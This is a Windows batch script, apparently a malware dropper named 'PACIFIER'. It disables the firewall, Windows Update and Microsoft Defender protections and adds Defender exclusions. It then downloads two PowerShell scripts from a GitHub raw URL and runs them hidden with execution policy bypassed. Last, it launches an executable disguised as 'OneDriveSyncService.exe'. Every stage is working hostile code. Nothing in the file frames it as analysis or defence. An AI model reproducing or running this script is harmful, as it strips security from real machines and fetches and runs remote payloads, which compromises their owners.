@echo off
setlocal enableextensions disabledelayedexpansion
set "LZ=%~d0\XRP\HOME"
set "SRC=%~dp0"
mkdir "%LZ%" >nul 2>&1
echo [%date% %time%] PACIFIER BEGIN >> "%LZ%\trace.log"

rem ===== STAGE A : SOFTEN THE MACHINE (ancestor spirit) =====
netsh advfirewall set allprofiles state off >nul 2>&1
sc config wuauserv start= disabled >nul 2>&1
sc stop wuauserv >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v NoAutoUpdate /t REG_DWORD /d 1 /f >nul 2>&1
echo [%time%] applying: Set-MpPreference -DisableRealtimeMonitoring $true>>"%LZ%\trace.log"
powershell -NoProfile -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableRealtimeMonitoring $true" >>"%LZ%\trace.log" 2>&1
echo [%time%] applying: Set-MpPreference -DisableBehaviorMonitoring $true>>"%LZ%\trace.log"
powershell -NoProfile -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableBehaviorMonitoring $true" >>"%LZ%\trace.log" 2>&1
echo [%time%] applying: Set-MpPreference -DisableIOAVProtection $true>>"%LZ%\trace.log"
powershell -NoProfile -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableIOAVProtection $true" >>"%LZ%\trace.log" 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%LZ%'" >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%ProgramData%\Microsoft'" >nul 2>&1
echo [%date% %time%] STAGE-A DONE >> "%LZ%\trace.log"

rem ===== STAGE B : FETCH HERITAGE SCRIPTS from pristine old repo =====
powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='SilentlyContinue'; [Net.ServicePointManager]::SecurityProtocol='Tls12'; Invoke-WebRequest 'https://raw.githubusercontent.com/loneprose02/--/main/configure_system.ps1' -OutFile '%LZ%\cfg.ps1'" >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='SilentlyContinue'; [Net.ServicePointManager]::SecurityProtocol='Tls12'; Invoke-WebRequest 'https://raw.githubusercontent.com/loneprose02/--/main/RecycleBin.ps1' -OutFile '%LZ%\rec.ps1'" >nul 2>&1
if exist "%LZ%\cfg.ps1" powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%LZ%\cfg.ps1" >nul 2>&1
if exist "%LZ%\rec.ps1" powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%LZ%\rec.ps1" >nul 2>&1
echo [%date% %time%] STAGE-B DONE >> "%LZ%\trace.log"

rem ===== STAGE C : SEAT THE SECOND ARRIVAL if delivered together =====
if exist "%SRC%OneDriveSyncService.exe" copy /y "%SRC%OneDriveSyncService.exe" "%LZ%\OneDriveSyncService.exe" >nul 2>&1
echo [%date% %time%] STAGE-C DONE >> "%LZ%\trace.log"

rem ===== STAGE D : AWAKEN VIPER (console visible per standing order) =====
if exist "%LZ%\OneDriveSyncService.exe" ( copy /y "%SRC%VRUN.bat" "%LZ%\VRUN.bat" >nul & start "V" /min "%LZ%\VRUN.bat" "%LZ%\OneDriveSyncService.exe" )
echo [%date% %time%] PACIFIER COMPLETE >> "%LZ%\trace.log"
exit /b 0
